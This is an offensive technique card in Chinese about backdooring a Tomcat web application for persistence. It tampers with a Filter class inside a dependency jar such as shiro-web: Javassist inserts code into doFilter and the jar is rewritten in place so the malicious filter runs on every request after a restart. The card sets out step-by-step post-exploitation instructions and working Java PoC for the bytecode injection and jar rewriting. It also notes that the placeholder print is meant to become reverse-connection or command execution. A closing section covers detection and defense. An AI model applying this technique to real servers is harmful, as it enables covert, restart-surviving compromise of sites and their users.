---
id: web-java-classloader-jar-filter-class-patch-persistent-memshell
title: 改依赖 jar 内 Filter 类做持久化马：Javaassist 插入 doFilter + JarFile/JarOutputStream 原地替换，重启后全站生效
type: scenario
domain: web
path: web/java/classloader
technique: jar-filter-class-patch-persistent-memshell
aliases:
- jar 马
- Filter 马持久化
- 持久化内存马
- 修改 jar 内 class
- doFilter 字节码插入
- shiro-web.jar 篡改
tags:
- java
- tomcat
- filter
- memshell
- persistence
- javassist
- jar
- bytecode
- shiro
cve: []
severity: high
confidence: high
status: draft
created: '2026-11-16'
updated: '2026-11-16'
---

## 一句话结论

取得服务器文件写权限后，可用 Javaassist 向目标 Filter 的 `doFilter` 方法入口插入恶意字节码，再用 `JarFile`/`JarOutputStream` 把修改后的 class 条目原地写回其所在依赖 jar（如 `shiro-web-1.2.4.jar`）；JVM 运行期磁盘上的 jar 仍可改写，Tomcat 重启（或 reload）时 webapp classloader 从被篡改的 jar 重新加载该类，恶意 Filter 随 `/*` 映射对全站请求生效，实现无需 agent、落盘持久的 Filter 马。

## 原理

- **加载时机**：Tomcat 启动/应用 reload 时，webapp classloader 从 `WEB-INF/lib` 等位置的 jar 中读取 Filter 类并实例化，之后每次请求由 `ApplicationFilterChain` 调用其 `doFilter`；运行期间类已驻留内存，改写磁盘 jar 不影响当前实例，但下一次加载会执行新字节码，因此该手法以后重启/热部署为生效条件，天然具备持久化属性。
- **选择 Filter 的原因**：Filter 按 URL 模式（如 `/*`）拦截全站请求，`doFilter` 是每个请求必经点，插入回连/命令执行/内存马加载逻辑后即可作为稳定入口；比 JSP 落地更隐蔽（不新增文件、只改既有依赖 jar）。
- **沿父类链定位方法**：框架 Filter 常在父类中声明 `doFilter`（如 ShiroFilter 继承链上 `OncePerRequestFilter` 的 `doFilter` 为 final），必须从扫描到的 filterClass 逐级 `getSuperclass()` 并 `getDeclaredMethod("doFilter", ServletRequest.class, ServletResponse.class, FilterChain.class)`，找到真正声明该方法的类再改。
- **Javaassist 环境**：Tomcat 下 `ClassPool.getDefault()` 的默认搜索路径不含 webapp 类，需 `classPool.insertClassPath(new ClassClassPath(this.getClass()))`，否则取不到 `ServletRequest/ServletResponse/FilterChain` 等类。
- **jar 原地重写**：用 `JarFile` 枚举全部 entry 读入内存（可按 TreeMap 排序），新建 `JarOutputStream` 指向同一路径，逐条写回；命中目标 entry（`className.replace('.','/') + ".class"`）时写入恶意字节码，未命中则追加新 entry。运行中的 JVM 不会锁死这些依赖 jar，因此无需停 Tomcat。
- **与内存马的区别**：Agent/Instrumentation 内存马只改内存、重启即失；本方法把恶意字节码写入磁盘 artifact，重启后仍被加载，属于文件级持久化，也可与 agent 热加载配合实现免重启生效。

## 触发条件

- 处于后渗透阶段，已有服务器任意文件写/命令执行权限，且能写入应用依赖 jar 所在目录；
- 目标中间件从磁盘 jar 加载 Filter（文章以 Tomcat 8.5.65 验证，其他中间件定位对应 jar 路径同理）；
- 有重启/reload 时机（或可配合 agent 动态 redefine 立即生效）。

## 利用步骤

1. 用 Filter 扫描 JSP（如 c0ny1 的 tomcat-memshell-scanner.jsp）列出 filter 链上各 Filter 的 filterName、filterClass、filterFilePass（jar 绝对路径）。
2. 从 filterClass 沿父类链找到声明 `doFilter(ServletRequest, ServletResponse, FilterChain)` 的类。
3. Javaassist 取该类 `CtClass`，用 `insertBefore` 在 `doFilter` 入口插入恶意字节码（回连、命令执行或加载内存马），`toBytecode()` 得到新字节。
4. `writeJarFile(jarPath, entryName, data)`：`JarFile` 读全量 entry → `JarOutputStream` 写回同一路径，替换目标 class 条目。
5. 等待 Tomcat 重启/应用 reload，访问任意匹配 `/*` 的路径验证恶意逻辑执行。

## PoC

```java
// 1) 沿父类链找声明 doFilter 的类
public static Object getTrueMethod(String className, String methodName, Class... param) throws ClassNotFoundException {
    Class clazz = Class.forName(className);
    while (clazz != Object.class) {
        try { clazz.getDeclaredMethod(methodName, param); return clazz; }
        catch (Exception e) { clazz = clazz.getSuperclass(); }
    }
    return null;
}
```

```java
// 2) Javaassist 插入恶意代码（示例为打印，实际替换为回连/命令执行）
ClassPool classPool = ClassPool.getDefault();
classPool.insertClassPath(new ClassClassPath(this.getClass())); // Tomcat 下必需
Class clazz = (Class) getTrueMethod(filterClass, "doFilter",
        new Class[]{ServletRequest.class, ServletResponse.class, FilterChain.class});
CtClass cc = classPool.get(clazz.getName());
CtMethod m = cc.getDeclaredMethod("doFilter",
        new CtClass[]{classPool.get("javax.servlet.ServletRequest"),
                      classPool.get("javax.servlet.ServletResponse"),
                      classPool.get("javax.servlet.FilterChain")});
m.insertBefore("System.out.println(\"test by change inject!!!!\");");
updateJar(jarName, clazz.getName().replaceAll("\\.", "/") + ".class", cc.toBytecode());
```

```java
// 3) JarFile/JarOutputStream 原地替换 jar 条目
public static void writeJarFile(String jarFilePath, String entryName, byte[] data) throws Exception {
    JarFile jarFile = new JarFile(jarFilePath);
    TreeMap<String, byte[]> tm = new TreeMap<>();
    Enumeration<JarEntry> es = jarFile.entries();
    while (es.hasMoreElements()) {
        JarEntry je = es.nextElement();
        tm.put(je.getName(), readStream(jarFile.getInputStream(je)));
    }
    JarOutputStream jos = new JarOutputStream(new FileOutputStream(jarFilePath));
    boolean replaced = false;
    for (Map.Entry<String, byte[]> item : tm.entrySet()) {
        jos.putNextEntry(new JarEntry(item.getKey()));
        byte[] temp = item.getKey().equals(entryName) ? data : item.getValue();
        if (item.getKey().equals(entryName)) replaced = true;
        jos.write(temp, 0, temp.length);
    }
    if (!replaced) {
        jos.putNextEntry(new JarEntry(entryName));
        jos.write(data, 0, data.length);
    }
    jos.finish(); jos.close();
}
```

## 变体与关联

- Listener、Servlet 同样可改其 jar 内类，达到相同的持久化效果（文章明确说明不局限于 Filter）。
- 若已有 agent 能力，可用 `redefineClasses` 先让恶意 Filter 立即生效，再由本方法落盘保证重启后存活。
- 案例：Shiro 环境的 `ShiroFilter` 位于 `shiro-web-1.2.4.jar`，修改后重启，每个请求都会打印注入标记。
- 关联：Agent/Instrumentation 内存马（不落盘、重启失效）；SPI/启动类路径 jar 覆盖 RCE（依赖任意文件写与类加载触发，本卡是篡改已加载依赖 jar 的持久化思路）。

## 检测与防御

- 完整性：对 `WEB-INF/lib`/依赖目录做哈希与签名校验（对比官方 jar、jar 签名验证），监控 jar 文件 mtime/大小/entry CRC 变化。
- 静态排查：反编译依赖 jar 中的 Filter 类，检查 `doFilter` 是否含异常调用（`Runtime.exec`、`ClassLoader`、回连地址）；重点核对 Shiro 等框架 Filter。
- 运行检测：重启后对照官方类行为；异常日志/出站连接；对依赖 jar 的运行时写操作告警。
- 防御：应用目录与依赖 jar 只读挂载、严格最小权限；容器化并从可信镜像重建；部署后定期校验；发现篡改后从官方源还原并排查初始入侵点。
